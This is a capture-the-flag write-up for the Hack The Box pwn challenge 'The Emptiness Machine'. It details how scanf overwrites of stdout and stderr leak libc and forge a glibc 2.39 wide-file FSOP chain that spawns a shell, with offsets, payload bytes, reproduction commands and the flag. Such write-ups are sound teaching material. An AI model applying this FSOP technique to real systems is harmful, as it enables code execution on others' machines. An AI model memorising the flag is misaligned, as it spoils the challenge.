# The Emptiness Machine

## Category
Pwn

## Summary
The binary passes `stdout` and `stderr` as `%s` destinations to `scanf`, so both inputs overwrite libc `FILE` objects.  A 32-byte `stdout` overwrite leaks libc on the next `printf`; the second 224-byte `stderr` overwrite forges a glibc 2.39 wide-file FSOP object.  During `exit()`, `_IO_flush_all()` calls `_IO_wfile_overflow() -> _IO_wdoallocbuf()`, whose unchecked wide vtable call is redirected to `system(stderr)`.  The command stored at the start of `stderr` is `$0`, spawning `/bin/sh`.

## Protections
```text
PIE enabled, NX enabled, Full RELRO, no canary
IBT and SHSTK marked enabled
RUNPATH ./glibc/, libc BuildID 8e9fd827446c24067541ac5390e6f527fb5947bb
```

## Important offsets
```text
main scanf sinks:     scanf("%40s", stdout), scanf("%224s", stderr)
libc _IO_2_1_stdout_: 0x2045c0
libc _IO_2_1_stderr_: 0x2044e0
libc _IO_wfile_jumps: 0x202228
libc system:          0x58750
stderr lock:          libc+0x205700
leak formula:         libc_base = leak - (_IO_2_1_stdout_ + 0x84)
```

## Steps
1. Send `p64(0xfbad1800)+p64(0)*3` to the first prompt.  Its length is 32, so scanf's NUL byte clears the low byte of `stdout->_IO_write_base` while preserving nearby libc pointers.
2. The following `printf` flushes bytes from `stdout+0x40` and leaks a pointer at `stdout+0x84`.
3. Compute libc base with `leak - 0x204644`.
4. Overwrite `stderr` with a forged wide FILE:
   - `stderr->_wide_data = stderr-0x10`
   - `stderr->_mode = 1`
   - `stderr->vtable = _IO_wfile_jumps`
   - fake wide vtable call at `+0x68 = system`
   - command at `stderr` is `$0\0`.
5. Return from `main`; libc exit flushing triggers the FSOP chain and spawns a shell.

## Reproduce
```bash
cd '/home/kali/Documents/CNCC-2026/HTB_CTF/PWN/The Emptiness Machine/challenge'
python3 -m py_compile exploit.py
python3 exploit.py
# remote form:
python3 exploit.py REMOTE HOST=<host> PORT=<port>
```

Note: the second `%s` input cannot contain whitespace bytes.  The exploit automatically reconnects until ASLR gives whitespace-free libc pointer bytes for the forged `stderr` object.

## Flag
```text
HTB{f4ll1ng_4_th3_pr0m1s3_0f_th3_3mptin355_m4ch1ne :)_d773e6aa1ece9926772489f41d2ff765}
```
